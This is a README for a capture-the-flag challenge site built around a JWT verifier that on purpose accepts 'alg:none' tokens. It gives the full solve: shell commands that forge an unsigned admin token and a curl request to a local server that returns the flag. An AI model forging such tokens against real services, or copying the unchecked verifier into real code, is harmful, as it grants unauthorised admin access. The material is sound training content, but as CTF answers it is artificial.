# sso-internal

Standalone port of the hub's own already-verified JWT `alg:none` demo
(`techhunt-2026-main/src/lib/server/secretCookieAuth.ts` and friends) —
same vulnerability, but as its own themed SvelteKit+Tailwind site so it
can actually live on a real hidden subdomain, discoverable via a public
certificate-transparency log (e.g. `crt.sh`) rather than being reachable
from inside the hub's own navigation (where nothing would need
discovering). The token issue/verify logic itself lives in
`src/lib/server/token.js` (a plain JS port of the original TS file,
unchanged behavior).

The page also renders `src/lib/ClassifiedMemo.svelte`, a real port of
fightclub-akrist-main/FightClub.jsx's `Redact`/`Dossier` components
(same CSS classes, same "declassify" gag that always denies access) —
a deliberate misdirection, since the actual bypass here isn't reading
this memo's redactions, it's forging your own `alg:none` token.

## Running it

```bash
npm install   # from challenges/ root, first time — see ../../DEPLOYMENT.md
npm run dev   # inside this directory
# -> http://localhost:5173 (or whatever port Vite picks)
```

## Solve path (verified against the SvelteKit build, not just the original)

1. `POST /issue` hands you a normal-looking, HMAC-signed guest token
   (three base64url segments, JWT-shaped).
2. The verifier trusts **any** token whose header says `{"alg":"none"}`
   without checking a signature at all — because there isn't one to
   check. Forge one by hand:

```
$ echo -n '{"alg":"none"}' | base64 | tr -d '=' | tr '/+' '_-'
eyJhbGciOiJub25lIn0
$ echo -n '{"role":"admin"}' | base64 | tr -d '=' | tr '/+' '_-'
eyJyb2xlIjoiYWRtaW4ifQ
$ curl -s http://localhost:5180/ -H "Cookie: session=eyJhbGciOiJub25lIn0.eyJyb2xlIjoiYWRtaW4ifQ."
...Access granted. Flag: flag{alg_n0ne_1s_n0_alg_at_all}
```

Note the trailing `.` — an `alg:none` JWT still needs the third
(signature) segment present in the string, just empty.

## TODO (organizer)

- [ ] Deploy to a real hidden subdomain (not linked from the hub or any
      other challenge site) and update `site_url` in `content.ts`
- [ ] Once deployed, request its TLS cert so it actually appears in
      crt.sh — that's the intended discovery path, not "guess the
      subdomain"
- [ ] The hub's own `src/app/(dash)/bonus/secret-cookie/` page is the
      original, now-superseded version of this same mechanic — fine to
      leave (harmless) or remove once this standalone site is live
